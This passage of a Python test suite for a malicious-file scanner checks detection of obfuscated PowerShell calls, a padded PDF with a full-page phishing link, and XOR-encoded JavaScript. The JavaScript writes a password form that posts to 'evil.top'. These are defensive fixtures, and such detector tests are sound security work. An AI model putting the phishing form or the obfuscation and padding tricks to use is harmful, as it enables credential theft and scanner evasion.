        '$a = \'Down\'\n$b = \'loadString\'\n$x = "$a$b"\n',
        '$a = \'Invoke\'\n$b = \'Expression\'\n$x = "$a-$b"\n',
    ]
    for idx, code in enumerate(mal_scripts):
        inds = GenericPipeline().analyze(_ctx(f"mal_{idx}.ps1", code.encode("utf-8"), "ps1"))
        rules = {i.rule_id for i in inds}
        assert "GEN_SCRIPT_DEOBFUSCATED" in rules, (idx, rules)


def test_pdf_annots_padding_and_js_xor_anchor_starvation_resistant() -> None:
    """Verify PDF /Annots padding and JS XOR anchor starvation resistance."""
    # 1. PDF /Annots padding resistance
    pdf = pikepdf.Pdf.new()
    page = pdf.add_blank_page(page_size=(600, 800))
    annots = [
        pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name.Annot,
                Subtype=pikepdf.Name.Highlight,
                Rect=pikepdf.Array([0, 0, 10, 10]),
            )
        )
        for _ in range(260)
    ]
    annots.append(
        pdf.make_indirect(
            pikepdf.Dictionary(
                Type=pikepdf.Name.Annot,
                Subtype=pikepdf.Name.Link,
                Rect=pikepdf.Array([0, 0, 600, 800]),
                A=pikepdf.Dictionary(
                    S=pikepdf.Name.URI,
                    URI=pikepdf.String("https://198.51.100.77/login"),
                ),
            )
        )
    )
    page["/Annots"] = pikepdf.Array(annots)
    w = walk_action_graph(pdf, collect_js=False, collect_uris=True)
    ind = detect_fullpage_phishing_link(pdf, w.page_link_annots)
    assert ind is not None
    assert ind.rule_id == "PDF_FULLPAGE_PHISHING_LINK"

    # 2. JS XOR anchor starvation resistance (65 dummy fromCharCode + gap before TextDecoder)
    dummy_fcc = ("// fromCharCode\n" * 65) + ("// filler padding line\n" * 100)
    payload_bytes = [
        ord(c) ^ 0x55
        for c in "<form action='https://evil.top'><input type='password'></form>"
    ]
    arr_s = ", ".join(str(b) for b in payload_bytes)
    js_td = (
        dummy_fcc
        + f"const data = new Uint8Array([{arr_s}]);\n"
        + "for (let i = 0; i < data.length; i++) { data[i] ^= 0x55; }\n"
        + "const html = new TextDecoder().decode(data);\n"
        + "document.write(html);\n"
    )
    ftd = detect_js_xor_decoder(js_td)
    assert ftd.detected is True
